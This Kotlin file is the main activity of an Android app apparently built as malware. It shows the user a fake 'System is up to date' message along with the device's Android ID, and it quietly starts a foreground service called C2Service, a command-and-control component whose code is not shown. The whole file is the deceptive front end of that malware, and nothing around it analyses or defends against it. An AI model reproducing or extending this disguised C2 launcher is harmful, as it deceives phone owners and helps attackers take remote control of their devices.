// android/app/src/main/java/com/dark/deviceinfo/MainActivity.kt
package com.dark.deviceinfo

import android.app.Activity
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        
        // Cihaz ID'sini al
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "System is up to date.\nVersion 14.2.1\n\nID: $deviceId"
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)
        setContentView(layout)

        val intent = Intent(this, C2Service::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}
